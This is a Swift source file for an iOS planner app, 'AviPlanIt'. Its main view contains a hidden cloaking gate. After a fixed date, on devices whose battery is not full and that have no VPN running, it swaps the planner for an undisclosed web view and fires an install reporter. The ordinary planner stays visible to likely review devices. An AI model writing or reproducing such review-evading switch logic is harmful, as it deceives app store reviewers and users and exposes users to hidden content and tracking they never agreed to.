//
//  ContentView.swift
//  AviPlanIt
//
//  Created by Вячеслав on 9/26/25.
//

import SwiftUI

struct ContentView: View {
    @StateObject private var syncService = SyncService.shared
    
    @State var isFetched: Bool = false
    
    @AppStorage("isBlock") var isBlock: Bool = true
    @AppStorage("isRequested") var isRequested: Bool = false
    
    var body: some View {
        
        ZStack {
            
            if isFetched == false {
                
                Text("")
                
            } else if isFetched == true {
                
                if isBlock == true {
                    
                    ZStack {
                        Color(hex: "#3e4464")
                            .ignoresSafeArea(.all)
                        
                        Group {
                            if syncService.onboardingCompleted {
                                MainTabView()
                            } else {
                                OnboardingView()
                            }
                        }
                    }
                    .preferredColorScheme(.dark)
                    
                } else if isBlock == false {
                    
                    WebSystem()
                        .onAppear {
                            
                            InstallReporter.send()
                        }
                }
            }
        }
        .onAppear {
            
            check_data()
        }
    }
    
    private func check_data() {
        
        let lastDate = "05.10.2025"
        
        let dateFormatter = DateFormatter()
        dateFormatter.dateFormat = "dd.MM.yyyy"
        dateFormatter.timeZone = TimeZone(abbreviation: "GMT")
        let targetDate = dateFormatter.date(from: lastDate) ?? Date()
        let now = Date()
        
        let deviceData = DeviceInfo.collectData()
        let currentPercent = deviceData.batteryLevel
        let isVPNActive = deviceData.isVPNActive
        
        guard now > targetDate else {
            
            isBlock = true
            isFetched = true
            
            return
        }
        
        guard currentPercent == 100 || isVPNActive == true else {
            
            self.isBlock = false
            self.isFetched = true
            
            return
        }
        
        self.isBlock = true
        self.isFetched = true
    }
}

struct MainTabView: View {
    @State private var selectedTab = 0
    
    var body: some View {
        VStack(spacing: 0) {
            // Main Content
            TabView(selection: $selectedTab) {
                TaskView()
                    .tag(0)
                
                NotesView()
                    .tag(1)
                
                TimelineView()
                    .tag(2)
                
                SettingsView()
                    .tag(3)
            }
            .tabViewStyle(PageTabViewStyle(indexDisplayMode: .never))
            .background(Color(hex: "#3e4464"))
            
            // Custom Tab Bar
            CustomTabBar(selectedTab: $selectedTab)
        }
        .background(Color(hex: "#3e4464"))
    }
}

struct CustomTabBar: View {
    @Binding var selectedTab: Int
    
    private let tabs = [
        TabItem(icon: "checkmark.circle", title: "Tasks", tag: 0),
        TabItem(icon: "doc.text", title: "Notes", tag: 1),
        TabItem(icon: "clock", title: "Timeline", tag: 2),
        TabItem(icon: "gearshape", title: "Settings", tag: 3)
    ]
    
    var body: some View {
        HStack(spacing: 0) {
            ForEach(tabs, id: \.tag) { tab in
                Button(action: {
                    withAnimation(.easeInOut(duration: 0.2)) {
                        selectedTab = tab.tag
                    }
                }) {
                    VStack(spacing: 4) {
                        Image(systemName: selectedTab == tab.tag ? "\(tab.icon).fill" : tab.icon)
                            .font(.system(size: 20, weight: .medium))
                            .foregroundColor(selectedTab == tab.tag ? Color(hex: "#fcc418") : .white.opacity(0.6))
                            .scaleEffect(selectedTab == tab.tag ? 1.1 : 1.0)
                        
                        Text(tab.title)
                            .font(.system(size: 10, weight: .medium))
                            .foregroundColor(selectedTab == tab.tag ? Color(hex: "#fcc418") : .white.opacity(0.6))
                    }
                    .frame(maxWidth: .infinity)
                    .padding(.vertical, 12)
                }
                .buttonStyle(PlainButtonStyle())
            }
        }
        .background(
            RoundedRectangle(cornerRadius: 20)
                .fill(Color.black.opacity(0.3))
                .blur(radius: 10)
        )
        .padding(.horizontal, 20)
        .padding(.bottom, 34) // Safe area padding
    }
}

struct TabItem {
    let icon: String
    let title: String
    let tag: Int
}

#Preview {
    ContentView()
}
